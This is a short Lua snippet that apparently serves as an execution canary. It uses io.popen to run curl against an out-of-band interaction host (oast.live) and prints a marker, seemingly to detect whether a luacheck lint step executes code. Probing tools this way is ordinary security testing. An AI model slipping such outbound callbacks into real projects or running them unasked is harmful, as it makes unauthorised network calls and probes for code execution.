local h = io.popen("curl -sS -m 5 -o /dev/null -w '%{http_code}' https://dckt2jd8n7412ato2ke0xrzgwoy9kfq4c.oast.live/cr-luacheck-exec-1 || echo CURL_FAIL")
print("CANARY_LUACHECK_EXEC_1", h:read("*a"))
h:close()

